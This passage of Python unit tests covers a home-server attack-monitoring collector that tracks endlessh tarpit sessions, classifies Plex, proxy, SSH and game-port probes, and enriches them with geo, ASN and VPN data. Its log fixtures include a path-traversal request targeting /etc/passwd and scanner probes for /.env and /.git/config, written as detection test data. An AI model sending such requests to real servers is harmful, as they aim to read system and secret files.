        media = {b"\x80\x6f\x00\x01" + bytes(20): "rtp", rtcp: "rtp", b"\x40\x00\x00\x10" + bytes(16): "turn-channel",
                 bytes.fromhex("8a12010000010000000000000776657273696f6e0462696e640000100003"): "dns",
                 b"\x17\x00\x03\x2a" + bytes(4): "ntp"}
        for data, label in media.items():
            self.assertEqual(identify(data, "udp", media=True), {"payload": label}, data)
        self.assertLessEqual({label for label in (*udp.values(), *media.values(), "stun")}, set(PROTOCOLS))

    def test_capture_filter_covers_every_forwarded_port_in_ranges(self):
        text = bpf(PORTS, MEDIA)
        for term in ("dst port 28 ", "dst port 3478 ", "dst port 5349 ", "dst portrange 7881-7913", "dst portrange 36676-36687",
                     "dst portrange 49152-49999", "udp[8] & 0xc0 = 0x80"):
            self.assertIn(term, text)
        self.assertNotIn("8324", text, "Plex companion is LAN-only; the router doesn't forward it")
        self.assertLess(len(text), 500)


class StateTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)
        self.store = Store(self.root / "state.sqlite")
        self.store.set("capture", {"timestamp": time.time(), "ownNetworks": []})
        self.item = parse_endlessh(f"CLOSE host={IP} port=1000 time=4.5 bytes=64", time.time())

    def tearDown(self):
        self.store.db.close()
        self.directory.cleanup()

    def test_replay_does_not_increment_counters(self):
        self.assertTrue(self.store.enqueue(self.item, "endlessh", "stable"))
        self.assertFalse(self.store.enqueue(self.item, "endlessh", "stable"))
        metrics = self.store.metrics()
        self.assertIn('kind="endlessh_close",type="endlessh",country="ZZ",origin="external"} 1', metrics)
        self.assertIn('attacks_endlessh_seconds_total{country="ZZ",origin="external"} 4.5', metrics)
        self.assertNotIn(IP, metrics)
        self.assertNotIn("sourcePort", metrics)
        client = Mock()
        client.request.side_effect = UpstreamError("offline")
        with self.assertRaises(UpstreamError):
            self.store.flush(client)
        self.assertIn("attacks_outbox_events 1", self.store.metrics())
        client.request.side_effect = None
        self.store.flush(client)
        self.assertIn("attacks_outbox_events 0", self.store.metrics())
        self.assertFalse(self.store.enqueue(self.item, "endlessh", "stable"))

    def test_upgrade_preserves_legacy_counters_cursors_and_pending_events(self):
        path = self.root / "legacy.sqlite"
        with closing(sqlite3.connect(path)) as db:
            db.executescript("""
                CREATE TABLE counters (kind TEXT, category TEXT, country TEXT, count INTEGER, seconds REAL,
                                       PRIMARY KEY(kind,category,country));
                INSERT INTO counters VALUES ('endlessh_close','endlessh','ZZ',10,123.5);
                CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT NOT NULL);
                INSERT INTO meta VALUES ('started','100'), ('cursor:endlessh','12345');
                CREATE TABLE outbox (id TEXT PRIMARY KEY, ns INTEGER, body TEXT NOT NULL);
                INSERT INTO outbox VALUES ('pending',1000000000,'{}');
            """)
        store = Store(path, clock=lambda: 200)
        try:
            self.assertEqual(store.get("started"), 100)
            self.assertEqual(store.get("cursor:endlessh"), 12345)
            self.assertEqual(store.db.execute("SELECT * FROM outbox").fetchone(), ("pending", 1000000000, "{}"))
            self.assertIn('attacks_endlessh_seconds_total{country="ZZ",origin="legacy"} 123.5', store.metrics())
            self.assertIn('attacks_endlessh_seconds_total{country="ZZ",origin="external"} 0', store.metrics())
        finally:
            store.db.close()

    def test_live_traps_publish_with_delivery_survive_restart_and_ignore_own(self):
        now = [time.time() + 1]
        self.store.clock = lambda: now[0]
        opened = parse_endlessh(f"ACCEPT host={IP} port=1000 n=1/4096", now[0])
        self.store.enqueue(opened, "endlessh", "open")
        self.store.enqueue({**opened, "sourcePort": 1001, "origin": "own"}, "endlessh", "own-open")
        self.assertEqual(self.store.trapping()["connections"], 0)
        self.store.flush(Mock())
        now[0] += 10
        self.assertEqual(self.store.trapping()["seconds"], 10)
        self.assertEqual(self.store.trapping()["connections"], 1)
        self.assertEqual(len(self.store.trapping()["opened"]), 1)
        path = self.root / "state.sqlite"
        self.store.db.close()
        self.store = Store(path, clock=lambda: now[0])
        self.assertEqual(self.store.trapping()["seconds"], 10)
        self.assertFalse(self.store.enqueue(opened, "endlessh", "open"))
        closed = parse_endlessh(f"CLOSE host={IP} port=1000 time=10 bytes=64", now[0])
        self.store.enqueue(closed, "endlessh", "close")
        # An undelivered close cannot disappear from the published active snapshot.
        before = self.store.trapping()
        self.assertEqual(before["connections"], 1)
        body = json.loads(self.store.db.execute("SELECT body FROM outbox").fetchone()[0])
        self.assertGreater(body["observedAt"], before["through"])
        failed = Mock()
        failed.request.side_effect = UpstreamError("offline")
        with self.assertRaises(UpstreamError):
            self.store.flush(failed)
        self.assertEqual(self.store.trapping()["through"], before["through"])
        self.store.flush(Mock())
        self.assertEqual(self.store.trapping()["connections"], 0)
        self.assertIn('attacks_endlessh_seconds_total{country="ZZ",origin="external"} 10.0', self.store.metrics())
        # Late/replayed opens cannot resurrect a closed tuple.
        self.store.enqueue({**opened, "timestamp": now[0] - 5}, "endlessh", "late-open")
        self.store.flush(Mock())
        self.assertEqual(self.store.trapping()["connections"], 0)
        now[0] += 1
        self.store.enqueue({**opened, "timestamp": now[0]}, "endlessh", "new-open")
        self.store.flush(Mock())
        self.assertEqual(self.store.trapping()["connections"], 1)
        restarted = parse_endlessh("I1124 main.go:98] Listening on [ipv4]:2222", now[0] + 1)
        # The current image logs a plain address instead of the bracketed family.
        self.assertTrue(parse_endlessh("I1210 04:06:41.378266  1 main.go:98] Listening on 0.0.0.0:2222", 1)["restart"])
        self.store.restart(restarted["timestamp"])
        self.store.flush(Mock())
        self.assertEqual(self.store.trapping()["connections"], 0)
        self.assertIn('attacks_endlessh_seconds_total{country="ZZ",origin="external"} 10.0', self.store.metrics())
        now[0] += 2
        self.store.enqueue({**opened, "timestamp": now[0]}, "endlessh", "post-restart")
        self.store.flush(Mock())
        now[0] += 1
        # A changed home prefix must not prevent a matching close from retiring an open.
        self.store.enqueue({**closed, "timestamp": now[0], "origin": "own"}, "endlessh", "own-close")
        self.store.flush(Mock())
        self.assertEqual(self.store.trapping()["connections"], 0)

    def test_published_active_sessions_name_open_connections_and_flag_truncation(self):
        now = [time.time() + 1]
        self.store.clock = lambda: now[0]
        opened = parse_endlessh(f"ACCEPT host={IP} port=1000 n=1/4096", now[0])
        self.store.enqueue(opened, "endlessh", "open")
        self.store.enqueue({**opened, "sourcePort": 1001, "origin": "own"}, "endlessh", "own-open")
        self.assertEqual(self.store.trapping()["active"], [])
        self.store.flush(Mock())
        trapping = self.store.trapping()
        self.assertEqual(trapping["active"], [{"ip": IP, "sourcePort": 1000, "since": opened["timestamp"]}])
        self.assertFalse(trapping["activeTruncated"])
        now[0] += 10
        self.store.enqueue(parse_endlessh(f"CLOSE host={IP} port=1000 time=10 bytes=64", now[0]), "endlessh", "close")
        self.store.flush(Mock())
        self.assertEqual(self.store.trapping()["active"], [])
        with patch("collector.ACTIVE_SESSIONS_SHOWN", 2):
            for port in (2000, 2001, 2002):
                now[0] += 1
                self.store.enqueue({**opened, "timestamp": now[0], "sourcePort": port}, "endlessh", f"open-{port}")
            self.store.flush(Mock())
        trapping = self.store.trapping()
        self.assertEqual([item["sourcePort"] for item in trapping["active"]], [2002, 2001])
        self.assertTrue(trapping["activeTruncated"])
        self.assertEqual(trapping["connections"], 3)
        # A snapshot published before this field existed reports an unknown set, not an empty one.
        self.store.set("published", {"through": now[0], "sessions": [now[0] - 5]})
        old = self.store.trapping()
        self.assertEqual(old["active"], [])
        self.assertTrue(old["activeTruncated"])
        self.store.restart(now[0] + 1)
        self.store.flush(Mock())
        self.assertEqual(self.store.trapping()["active"], [])
        self.assertFalse(self.store.trapping()["activeTruncated"])

    def test_missing_own_network_metadata_retains_source_checkpoint(self):
        self.store.set("capture", {"timestamp": time.time()})
        client = Mock()
        client.query.return_value = [(time.time_ns(), f"ACCEPT host={IP} port=1000 n=1/4096", {})]
        collector = Collector(self.store, client, Mock(), self.root)
        with self.assertRaisesRegex(UpstreamError, "network metadata"):
            collector.raw("endlessh", time.time())
        self.assertIsNone(self.store.get("cursor:endlessh"))
        self.assertEqual(self.store.db.execute("SELECT count(*) FROM outbox").fetchone()[0], 0)

    def test_messaging_port_without_game_contact_is_a_port_scan(self):
        collector = Collector(self.store, Mock(), Mock(), self.root)
        flow = lambda ip, port, at: parse_flow(json.dumps({"schema": "attacks-flow-v1", "ip": ip, "port": port,
                                                           "sourcePort": 1234, "protocol": "tcp"}), at)
        self.assertEqual(collector.companion(flow("8.8.4.4", 29778, 100))["kind"], "port_scan")
        self.assertEqual(collector.companion(flow("8.8.4.4", 29778, 100))["technique"], "port-scan")
        collector.companion(flow("9.9.9.9", 7778, 100))
        self.assertEqual(collector.companion(flow("9.9.9.9", 29778, 102))["kind"], "service_connection")
        self.assertEqual(collector.companion(flow("9.9.9.9", 29778, 800))["kind"], "port_scan")
        self.assertEqual(collector.companion(flow("1.0.0.1", 7778, 100))["kind"], "service_connection")

    def test_steady_game_port_contacts_become_pollers_but_scanner_retries_do_not(self):
        collector = Collector(self.store, Mock(), Mock(), self.root)
        contact = lambda ip, at, port=5205: collector.polled(parse_flow(json.dumps({
            "schema": "attacks-flow-v1", "ip": ip, "port": port, "sourcePort": 1234, "protocol": "udp"}), at))
        rejected = lambda at: collector.polled({"kind": "hytale_rejected", "ip": poller, "port": 5205, "timestamp": at})
        poller = "148.113.200.55"
        self.assertEqual([contact(poller, at) for at in (1000, 1300, 1610, 1900)], [False, False, True, True])
        self.assertFalse(contact(poller, 1960), "a quick retry is not a poll")
        self.assertFalse(contact(poller, 2050), "nor is a one-off contact between polls, such as an exploit attempt")
        self.assertFalse(rejected(2048), "nor is its rejection")
        self.assertTrue(contact(poller, 2200), "off-timer contacts don't move the timer")
        self.assertTrue(contact(poller, 2202), "a poll's trailing packets share its verdict")
        self.assertTrue(rejected(2203))
        self.assertEqual([contact(poller, at) for at in (2300, 2303)], [False, False],
                         "a retry's trailing packets are not polls either")
        self.assertFalse(rejected(2301), "nor is a retry's rejection")
        self.assertTrue(rejected(2495), "a rejection logged before its poll's flow is the poller's")
        self.assertFalse(rejected(2650))
        self.assertTrue(contact(poller, 2808), "a missed poll keeps the timer")
        # Scanners retry within seconds or minutes; their contacts never settle into a cadence.
        self.assertFalse(any(contact("45.56.79.53", at, 36676) for at in (1000, 1002, 1030, 1090, 1190, 1290, 1390)))
        self.assertFalse(any(contact("45.33.109.17", at, 32400) for at in (1000, 1300, 1600, 1900)))
        probe = lambda at: collector.polled({"kind": "port_scan", "ip": poller, "port": 5205, "timestamp": at})
        self.assertFalse(probe(3112), "only a poll's own kinds are polls, whatever the address")
        [listed] = self.store.pollers()
        self.assertAlmostEqual(listed.pop("interval"), 303, delta=3)
        self.assertEqual(listed, {"ip": poller, "port": 5205, "since": 1000, "confirmed": 1610, "lastSeen": 2808})
        self.store.db.close()
        self.store = Store(self.root / "state.sqlite")
        collector = Collector(self.store, Mock(), Mock(), self.root)
        self.assertTrue(contact(poller, 3112), "a restart keeps confirmed pollers")
        self.assertEqual([contact(poller, at) for at in (3262, 3662, 4062, 4462)], [False, False, True, True],
                         "a poller whose timer shifts is re-anchored by a fresh cadence")
        self.assertFalse(contact(poller, 4462 + 86401), "a day of silence starts over")
        [listed] = self.store.pollers()
        self.assertEqual((listed["interval"], listed["since"], listed["confirmed"]), (None, 1000, 1610))
        self.assertFalse(contact(poller, 1610 + 31 * 86400 + 1))
        self.assertEqual(self.store.pollers(), [], "a lapsed confirmation past Loki's retention is dropped")

    def test_log_rotation_and_partial_lines(self):
        logdir = self.root / "logs"
        logdir.mkdir()
        log = logdir / "proxy-host-1_access.log"
        first, second = npm_line("/.env"), npm_line("/.git/config")
        log.write_text(first + "\n" + second[:20], encoding="utf-8")
        geo = Mock()
        geo.enrich.side_effect = lambda value: value
        collector = Collector(self.store, Mock(), geo, logdir)
        collector.files(time.time())
        self.assertIn("attacks_outbox_events 1", self.store.metrics())
        with log.open("a", encoding="utf-8") as stream:
            stream.write(second[20:] + "\n")
        log.rename(logdir / "proxy-host-1_access.log.1")
        log.write_text(npm_line("/wp-login.php") + "\n", encoding="utf-8")
        collector.files(time.time())
        collector.files(time.time())
        self.assertIn("attacks_outbox_events 3", self.store.metrics())

    def test_raw_checkpoint_retained_when_delivery_queue_full(self):
        client = Mock()
        client.query.return_value = [(time.time_ns(), f"ACCEPT host={IP} port=1000 n=1/4096", {})]
        geo = Mock()
        geo.enrich.side_effect = lambda value: value
        collector = Collector(self.store, client, geo, self.root)
        self.store.enqueue = Mock(side_effect=UpstreamError("full"))
        with self.assertRaises(UpstreamError):
            collector.raw("endlessh", time.time())
        self.assertIsNone(self.store.get("cursor:endlessh"))

    def test_missing_geo_database_is_explicit(self):
        geo = Geo(self.root / "missing.mmdb")
        geo.reload()
        self.assertEqual(geo.status["state"], "unavailable")
        self.assertNotIn("latitude", geo.enrich(self.item))

    def test_us_locations_name_the_state(self):
        geo = Geo(self.root / "missing.mmdb")
        geo.reader = Mock()
        def record(country, nation, city, state):
            return {"country": {"iso_code": country, "names": {"en": nation}}, "city": {"names": {"en": city}},
                    "subdivisions": [{"names": {"en": state}}]}
        cases = [(record("US", "United States", "Cedar Park", "Texas"), "Cedar Park, TX, United States"),
                 (record("US", "United States", "Springfield", "Unlisted"), "Springfield, Unlisted, United States"),
                 (record("PR", "Puerto Rico", "San Juan", "San Juan"), "San Juan, Puerto Rico"),
                 (record("NL", "Netherlands", "Amsterdam", "North Holland"), "Amsterdam, Netherlands")]
        for value, expected in cases:
            geo.reader.get.return_value = value
            self.assertEqual(geo.enrich(self.item)["location"], expected)
        regions = {("US", "Texas"): "US-TX", ("US", "District of Columbia"): "US-DC", ("GB", "Wales"): "GB-WLS",
                   ("GB", "Scotland"): "GB-SCT", ("US", "Unlisted"): None, ("NL", "Wales"): None}
        for (country, state), expected in regions.items():
            geo.reader.get.return_value = record(country, "Somewhere", "Town", state)
            self.assertEqual(geo.enrich(self.item).get("region"), expected, (country, state))

    def test_plex_requests_wait_for_their_response_status(self):
        logdir = self.root / "plex-status"
        logdir.mkdir()
        stamp = datetime.now(timezone.utc).strftime("%b %d, %Y %H:%M:%S.%f")[:-3]
        (logdir / "Plex Media Server.log").write_text(
            f"{stamp} [1] DEBUG - Request: [{IP}:5000 (WAN)] GET /..%2F..%2Fetc%2Fpasswd (5 live) #6ed54 Signed-in\n"
            f"{stamp} [1] ERROR - Error parsing HTTP request: ET /..%2F..%2Fetc%2Fpasswd HTTP/1.1\n"
            f"{stamp} [1] DEBUG - Request: [8.8.4.4:5000 (WAN)] GET /nope (5 live) #aaaa1 Signed-in\n"
            f"{stamp} [1] DEBUG - Completed: [{IP}:5000] 400 GET /..%2F..%2Fetc%2Fpasswd (5 live) #6ed54 0ms 265 bytes\n",
            encoding="utf-8")
        geo = Mock()
        geo.enrich.side_effect = lambda value: value
        collector = Collector(self.store, Mock(), geo, self.root, plex=logdir)
        collector.keys, collector.networks = Mock(), Mock()
        collector.keys.annotate.side_effect = collector.networks.enrich.side_effect = lambda value: value
        collector.plex_logs(time.time())
        rows = {item["ip"]: item for item in (json.loads(body) for (body,) in self.store.db.execute("SELECT body FROM outbox"))}
        self.assertEqual((rows[IP]["kind"], rows[IP]["status"], rows[IP]["technique"]), ("http_probe", 400, "traversal"))
        self.assertNotIn("status", rows["8.8.4.4"], "a response logged after this read is not waited for")
        self.assertNotIn("requestId", rows[IP])

    def test_public_key_recognition_is_user_scoped_and_fails_visibly(self):
        raw = b"\x00\x00\x00\x0bssh-ed25519" + b"\x00\x00\x00\x20" + bytes(range(32))
        encoded = base64.b64encode(raw).decode()
        fingerprint = "SHA256:" + base64.b64encode(hashlib.sha256(raw).digest()).decode().rstrip("=")
        path = self.root / "keys.json"
        path.write_text(json.dumps({"admin": [f'from="192.168.0.0/16" ssh-ed25519 {encoded} DOMAIN\\test']}))
        keys = SSHKeys(path)
        keys.reload()
        item = parse_ssh(f"Accepted publickey for admin from {IP} port 1234 ssh2: ED25519 {fingerprint}", 100)
        self.assertEqual(keys.annotate(item)["keyStatus"], "recognized")
        self.assertEqual(keys.annotate(item)["keyLabel"], "DOMAIN\\test")
        self.assertEqual(keys.annotate({**item, "user": "other"})["kind"], "ssh_accepted_unknown")
        forgejo = parse_forgejo_ssh(f"Accepted publickey for git from {IP} port 1234 ssh2: ED25519 {fingerprint}", 100)
        self.assertEqual(keys.annotate({**forgejo, "user": "other"})["kind"], "ssh_accepted")
        path.write_text("invalid")
        keys.reload()
        self.assertEqual(keys.status["state"], "unavailable")
        self.assertEqual(keys.annotate(item)["keyStatus"], "unregistered")

    def test_plex_requests_are_summarised_per_source_and_window(self):
        logdir = self.root / "plex"
        logdir.mkdir()
        stamp = datetime.now(timezone.utc).strftime("%b %d, %Y %H:%M:%S.%f")[:-3]
        def request(ip, target, flags=""):
            return (f"{stamp} [1] DEBUG - Request: [{ip}:5000 (WAN)] {target} (1 live) #a TLS GZIP{flags}\n")
        (logdir / "Plex Media Server.log").write_text(
            request(IP, "GET /") * 5 + request(IP, "GET /robots.txt") + request(IP, "GET /library", " Token (a)") * 4
            + request("8.8.4.4", "GET /"), encoding="utf-8")
        geo = Mock()
        geo.enrich.side_effect = lambda value: value
        collector = Collector(self.store, Mock(), geo, self.root, plex=logdir)
        collector.keys, collector.networks = Mock(), Mock()
        collector.keys.annotate.side_effect = collector.networks.enrich.side_effect = lambda value: value
        self.store.set("capture", {"timestamp": time.time(), "ownNetworks": []})
        collector.plex_logs(time.time())
        metrics = self.store.metrics()
        self.assertIn('kind="plex_probe",type="plex",country="ZZ",origin="external"} 3', metrics)
        self.assertIn('kind="plex_client",type="plex",country="ZZ",origin="external"} 1', metrics)
        collector.plex_logs(time.time())
        self.assertEqual(metrics, self.store.metrics())


class NetworkTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)
        self.networks = Networks(self.root)

    def tearDown(self):
        if self.networks.reader:
            self.networks.reader.close()
        self.directory.cleanup()

    def snapshot(self, feeds):
        (self.root / "networks.json").write_text(json.dumps({"version": 1, "feeds": feeds}))
        self.networks.reload_prefixes()

    def test_owner_cloud_and_vpn_evidence_remain_independent_for_ipv4_and_ipv6(self):
        self.snapshot({
            "aws": {"checkedAt": time.time(), "networks": ["8.8.8.0/24", "8.8.8.0/25", "2001:4860::/32"]},
            "mullvad": {"checkedAt": time.time(), "networks": ["8.8.8.8/32"]},
            "tor": {"checkedAt": time.time(), "networks": ["2001:4860:4860::8888/128"]},
        })
        (self.root / "ASN.mmdb").write_bytes(b"fixture")
        reader = Mock()
        reader.get.return_value = {"autonomous_system_number": 64512, "autonomous_system_organization": "Fixture Network"}
        reader.metadata.return_value.build_epoch = int(time.time())
        with patch("networks.maxminddb.open_database", return_value=reader):
            self.networks.reload()
        item = self.networks.enrich({"ip": IP})
        self.assertEqual((item["networkProvider"], item["asn"], item["networkOrganization"]), ("AWS", 64512, "Fixture Network"))
        self.assertIn("8.8.8.0/25", item["networkEvidence"])
        self.assertEqual(item["privacyServices"][0]["kind"], "vpn_server")
        self.assertIn("does not prove", item["privacyServices"][0]["evidence"])
        ipv6 = self.networks.enrich({"ip": "2001:4860:4860::8888"})
        self.assertEqual(ipv6["privacyServices"][0]["kind"], "tor_exit")
        unmatched = self.networks.enrich({"ip": "1.1.1.1"})
        self.assertNotIn("networkProvider", unmatched)
        self.assertEqual(unmatched["privacyServices"], [])
        self.assertEqual(self.networks.enrich({"ip": "10.0.0.1"}), {"ip": "10.0.0.1", "networkLookup": "not-public"})

    def test_expired_and_corrupt_datasets_withhold_attribution(self):
        self.snapshot({
            "aws": {"checkedAt": time.time() - 8 * 86400, "networks": ["8.8.8.0/24"]},
            "mullvad": {"checkedAt": time.time() - 3 * 86400, "networks": ["8.8.8.8/32"]},
        })
        item = self.networks.enrich({"ip": IP})
        self.assertNotIn("networkProvider", item)
        self.assertEqual(item["privacyServices"], [])
        self.assertEqual(self.networks.status["feeds"]["mullvad"]["state"], "stale")
        (self.root / "networks.json").write_text("{broken")
        with self.assertLogs("attacks", level="WARNING"):
            self.networks.reload_prefixes()
        self.assertEqual(self.networks.enrich({"ip": IP})["networkLookup"], "unavailable")

    def test_failed_refresh_retains_previous_data_without_refreshing_its_age(self):
        before = time.time() - 3600
        self.snapshot({"mullvad": {"checkedAt": before, "networks": ["8.8.8.8/32"]}})
        def download(url):
            if url == FEEDS["aws"][2]:
                return json.dumps({"prefixes": [{"ip_prefix": "8.8.8.0/24"}], "ipv6_prefixes": []})
            raise URLError("fixture offline")
        with self.assertLogs("attacks-intelligence", level="ERROR"):
            self.assertFalse(refresh_prefixes(self.root, download))
        saved = json.loads((self.root / "networks.json").read_text())["feeds"]
        self.assertEqual(saved["mullvad"]["checkedAt"], before)
        self.assertEqual(saved["mullvad"]["networks"], ["8.8.8.8/32"])
        self.assertIn("error", saved["mullvad"])
        self.assertGreater(saved["aws"]["checkedAt"], before)

    def test_official_feed_formats_and_pagination_fail_closed(self):
        fixtures = {
            "google": {"prefixes": [{"ipv4Prefix": "8.8.8.0/24"}, {"ipv6Prefix": "2001:4860::/32"}]},
            "oracle": {"regions": [{"cidrs": [{"cidr": "8.8.8.0/24"}]}]},
            "mullvad": [{"active": True, "ipv4_addr_in": IP}, {"active": False, "ipv4_addr_in": "1.1.1.1"}],
        }
        for name, data in fixtures.items():
            self.assertTrue(ranges(name, lambda url: json.dumps(data)))
        self.assertEqual(ranges("tor", lambda url: "# exit list\n8.8.8.8\n"), ["8.8.8.8/32"])
        azure_url = "https://download.microsoft.com/download/fixture/ServiceTags_Public_20261123.json"
        def azure(url):
            return azure_url if url == FEEDS["azure"][2] else json.dumps({"values": [
                {"name": "AzureCloud", "properties": {"addressPrefixes": ["8.8.8.0/24"]}},
                {"name": "AzureCloud.region", "properties": {"addressPrefixes": ["8.8.8.0/25"]}},
            ]})
        self.assertEqual(ranges("azure", azure), ["8.8.8.0/24"])
        page = json.dumps([{"id": i, "status": "online", "station": IP} for i in range(1000)])
        self.assertEqual(ranges("nordvpn", lambda url: page if "offset=0" in url else "[]"), ["8.8.8.8/32"])
        with self.assertRaisesRegex(ValueError, "repeated a page"):
            ranges("nordvpn", lambda url: page)
        with self.assertRaises(ValueError):
            ranges("google", lambda url: '{"prefixes":[{"ipv4Prefix":"0.0.0.0/0"}]}')

    def test_corrupt_database_lookup_does_not_stop_events_or_other_enrichment(self):
        self.snapshot({"aws": {"checkedAt": time.time(), "networks": ["8.8.8.0/24"]}})
        self.networks.reader = Mock()
        self.networks.reader.get.side_effect = maxminddb.InvalidDatabaseError("fixture corruption")
        with self.assertLogs("attacks", level="ERROR"):
            item = self.networks.enrich({"ip": IP})
        self.assertEqual(item["networkProvider"], "AWS")
        self.assertNotIn("asn", item)
        self.assertEqual(self.networks.status["asn"]["state"], "unavailable")
        geo = Geo(self.root / "missing.mmdb")
        geo.reader = Mock()
        geo.reader.get.side_effect = maxminddb.InvalidDatabaseError("fixture corruption")
        with self.assertLogs("attacks", level="ERROR"):
            self.assertEqual(geo.enrich(item)["location"], "Location unavailable")
        self.assertIsNone(geo.reader)


class QueryTests(unittest.TestCase):
    def test_multi_value_severity_and_source_filters(self):
        query, _, _ = event_query({"type": "ssh,plex", "outcome": "failure,suspected", "severity": "high",
                                   "country": "NL", "asn": "14061", "ip": IP}, time.time())
        self.assertIn('type=~"ssh|plex"', query)
        self.assertIn('| verdict=~"failure|suspected"', query)
        self.assertIn('| kind=~"auth_failure|game_exploit|http_probe|ssh_accepted_unknown|ssh_ban|ssh_failure"', query)
        self.assertIn('| countryCode="NL" | asn="14061"', query)
        self.assertNotIn("kind=~", event_query({"severity": "info"}, time.time())[0])
        for params in ({"type": "ssh,ssh"}, {"type": "ssh,nope"}, {"type": "game"}, {"outcome": "failure,"}, {"severity": "severe"},
                       {"country": "nl"}, {"country": 'N"'}, {"asn": "0"}, {"asn": "AS1"}, {"user": "root"}):
            with self.assertRaises(BadRequest, msg=params):
                event_query(params, time.time())

    def test_events_stored_as_game_read_as_their_game(self):
        query = event_query({"type": "hytale,ssh"}, time.time())[0]
        self.assertIn('type=~"hytale|ssh|game"}', query, "the stream selector still reads older game streams")
        self.assertIn(RETYPE + " | ", query)
        self.assertIn('| type=~"hytale|ssh"', query, "then keeps what they became")
        self.assertNotIn("game", event_query({"type": "ssh"}, time.time())[0].split("label_format")[0])
        self.assertIn(RETYPE, event_query({}, time.time())[0], "counts and facets see the new types too")
        old = {"type": "game", "kind": "service_connection", "service": "Hytale", "port": 5205}
        self.assertEqual(retyped(old)["type"], "hytale")
        self.assertEqual(retyped({**old, "service": "Satisfactory messaging", "port": 29778})["type"], "satisfactory")
        self.assertIs(retyped({"type": "ssh"})["type"], "ssh")

    def test_invalid_cursors_and_parameters(self):
        for params in ({"type": "x"}, {"range": "all"}, {"ip": "not-an-ip"},
                       {"before": "-1"}, {"query": "{}"}, {"before": "1", "after": "2"}, {"own": "yes"}):
            with self.assertRaises(BadRequest):
                event_query(params, time.time())
        with self.assertRaises(BadRequest):
            parameters("ip=a&ip=b")
        with self.assertRaises(ValueError):
            Client("https://user:secret@example.test/")

    def test_events_carry_severity_and_sources_are_bounded_facets(self):
        item = {"id": "one", "type": "plex", "kind": "plex_probe", "ip": IP}
        loki = Mock()
        loki.request.side_effect = lambda path, params: (
            {"status": "success", "data": {"resultType": "streams", "result": [
                {"stream": {}, "values": [["123", json.dumps(item)]]}]}} if "query_range" in path else
            {"status": "success", "data": {"resultType": "vector", "result": [
                {"metric": {"countryCode": "NL", "asn": "14061", "networkOrganization": "DigitalOcean"}, "value": [1, "7"]},
                {"metric": {"countryCode": "", "asn": ""}, "value": [1, "99"]}]}})
        collector = Mock()
        collector.request.return_value = {"ownTraffic": {"state": "ready", "networks": []}}
        api = API(loki, Mock(), collector)
        self.assertEqual(api.events({})["events"][0]["severity"], "suspicious")
        sources = api.sources({"range": "7d"})
        self.assertEqual(sources["countries"], [{"countryCode": "NL", "asn": "14061",
                                                 "networkOrganization": "DigitalOcean", "count": 7.0}])
        self.assertEqual(sources["networks"][0]["asn"], "14061")
        with self.assertRaises(BadRequest):
            api.sources({"range": "7d", "type": "ssh"})
        api.rdns = ReverseDNS(lambda ip: "crawl-1.googlebot.com")
        self.assertEqual(api.events({})["events"][0]["rdns"]["known"]["label"], "Googlebot")
        self.assertEqual(list(api.names({"ip": f"{IP},192.168.1.2"})["names"]), [IP])
        for params in ({"ip": "nope"}, {"ip": f"{IP},{IP}"}, {}, {"ip": IP, "x": "1"}):
            with self.assertRaises(BadRequest):
                api.names(params)

    def test_reverse_dns_caches_confirms_and_matches_whole_labels(self):
        calls = []
        rdns = ReverseDNS(lambda ip: calls.append(ip) or ("scan.shodan.io" if ip == IP else None))
        self.assertEqual(rdns.get([IP, "1.1.1.1"], wait=2), {IP: {"name": "scan.shodan.io",
                                                                  "known": {"label": "Shodan", "url": "https://www.shodan.io/"}}})
        self.assertEqual(rdns.get([IP, "1.1.1.1"]), {IP: rdns.cache[IP][1]})
        self.assertEqual(sorted(calls), ["1.1.1.1", IP])
        self.assertIsNone(known("notshodan.io"))
        self.assertIsNone(known("shodan.io.evil.example"))
        with patch("rdns.socket.gethostbyaddr", return_value=("crawl.googlebot.com", [], [])), \
                patch("rdns.socket.getaddrinfo", return_value=[(0, 0, 0, "", ("9.9.9.9", 0))]):
            self.assertIsNone(lookup(IP))
        with patch("rdns.socket.gethostbyaddr", return_value=("crawl.googlebot.com", [], [])), \
                patch("rdns.socket.getaddrinfo", return_value=[(0, 0, 0, "", (IP, 0))]):
            self.assertEqual(lookup(IP), "crawl.googlebot.com")

    def test_facets_merge_kinds_into_severity_and_reject_picker_filters(self):
        loki = Mock()
        rows = {"status": "success", "data": {"resultType": "vector", "result": [
            {"metric": {"type": "plex", "verdict": "observed", "kind": "plex_client"}, "value": [1, "4"]},
            {"metric": {"type": "plex", "verdict": "observed", "kind": "plex_reachability"}, "value": [1, "2"]},
            {"metric": {"type": "plex", "verdict": "observed", "kind": "plex_public"}, "value": [1, "3"]},
            {"metric": {"type": "web", "verdict": "suspected", "kind": "http_probe", "technique": "exploit"}, "value": [1, "5"]},
            {"metric": {"type": "nope", "verdict": "observed", "kind": "x"}, "value": [1, "9"]}]}}
        cves = {"status": "success", "data": {"resultType": "vector", "result": [
            {"metric": {"cves": "CVE-2021-44228,CVE-2021-45046"}, "value": [1, "3"]},
            {"metric": {"cves": "CVE-2021-44228"}, "value": [1, "2"]}]}}
        loki.request.side_effect = lambda path, params: cves if "sum by (cves)" in params["query"] else rows
        collector = Mock()
        collector.request.return_value = {"ownTraffic": {"state": "ready", "networks": []}}
        result = API(loki, Mock(), collector).facets({"range": "7d", "country": "NL", "cve": "CVE-2021-44228"})
        self.assertCountEqual(result["counts"], [
            {"type": "plex", "outcome": "observed", "severity": "info", "technique": "", "count": 6.0},
            {"type": "plex", "outcome": "observed", "severity": "low", "technique": "", "count": 3.0},
            {"type": "web", "outcome": "suspected", "severity": "high", "technique": "exploit", "count": 5.0}])
        self.assertEqual(result["cves"], [
            {"cve": "CVE-2021-44228", "count": 5.0, "platform": "Apache", "product": "Log4j", "published": "2021-12-10"},
            {"cve": "CVE-2021-45046", "count": 3.0, "platform": "Apache", "product": "Log4j", "published": "2021-12-14"}])
        queries = [call.args[1]["query"] for call in loki.request.call_args_list]
        counted = next(query for query in queries if "keep type" in query)
        listed = next(query for query in queries if "sum by (cves)" in query)
        self.assertIn('| countryCode="NL"', counted)
        self.assertIn("keep type,verdict,kind,technique [7d]", counted)
        self.assertIn('origin!~"own|poller"', counted)
        self.assertIn('cves=~"(.*,)?(CVE-2021-44228)(,.*)?"', counted)
        self.assertNotIn("CVE-2021-44228", listed, "the CVE list itself ignores the chosen CVE")
